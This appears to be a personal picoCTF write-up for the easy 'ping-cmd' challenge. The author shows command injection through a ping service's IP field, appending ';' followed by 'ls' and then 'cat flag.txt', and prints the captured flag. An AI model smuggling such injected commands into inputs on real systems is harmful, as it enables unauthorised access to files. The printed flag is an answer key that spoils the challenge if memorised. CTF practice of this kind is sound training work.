---
title: "ping-cmd"
ctf: "picoCTF"
category: "General"
points: 100
difficulty: "Easy"
status: "Solved"
host_port: "nc mysterious-sea.picoctf.net 57334"
tags:
  - ctf
  - writeup
  - general
date: "2026-06-30"
---

# ping-cmd

> [!summary] Challenge Description
> **CTF:** `=this.ctf`
> **Category:** `=this.category`
> **Points:** `=this.points`
> **Difficulty:** `=this.difficulty`
> **Status:** `=this.status`
> **Host/Port:** `=this.host_port`
> 
> *Provide a brief summary of the challenge description here.*

---

## 🔍 Initial Triage & Recon

### 1. Basic Findings
- After connecting to the netcat port provided it says that the only ip it can ping into is google's IP, now the problem is after entering google's IP the netcat port closes automatically. 
```bash
> nc mysterious-sea.picoctf.net 56851
> 
> Enter an IP address to ping! (We have tight security because we only allow '8.8.8.8'): 8.8.8.8; ls
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
64 bytes from 8.8.8.8: icmp_seq=1 ttl=115 time=9.47 ms
64 bytes from 8.8.8.8: icmp_seq=2 ttl=115 time=9.48 ms
```

---

## 💡 Solution Path

### Step 1: Analysis
*After establishing a connection thru netcat, I observed 2 things.*

> [!info] Observations
> - Firstly, No matter what IP you ping, there will always be an output, maybe its a gibberish?
> - Second, it says in the clues that I can run multiple commands at the same time. 

### Step 2: Implementation
*After knowing that I can run multiple commands at the same time, I tried to use the 'ls' command to list the files that are present inside the netcat server, and it worked, it then listed files inside* 

```bash
❯ nc mysterious-sea.picoctf.net 57334
Enter an IP address to ping! (We have tight security because we only allow '8.8.8.8'): 8.8.8.8; ls
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
64 bytes from 8.8.8.8: icmp_seq=1 ttl=115 time=9.47 ms
64 bytes from 8.8.8.8: icmp_seq=2 ttl=115 time=9.48 ms

--- 8.8.8.8 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1002ms
rtt min/avg/max/mdev = 9.466/9.472/9.478/0.006 ms
flag.txt
script.sh
```

### Step 3: Attack
*After listing all the files inside the server, I then figured out that there is a 'flag.txt' inside, I then used cat command to know the content inside that text file* 

```bash
❯ nc mysterious-sea.picoctf.net 57334
Enter an IP address to ping! (We have tight security because we only allow '8.8.8.8'): 8.8.8.8; cat flag.txt
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
64 bytes from 8.8.8.8: icmp_seq=1 ttl=115 time=9.46 ms
64 bytes from 8.8.8.8: icmp_seq=2 ttl=115 time=9.51 ms

--- 8.8.8.8 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1002ms
rtt min/avg/max/mdev = 9.455/9.484/9.513/0.029 ms
picoCTF{p1nG_c0mm@nd_3xpL0it_su33essFuL_b75fc848}
```

---

## 🏁 Flag
```txt
picoCTF{p1nG_c0mm@nd_3xpL0it_su33essFuL_b75fc848}
```

---
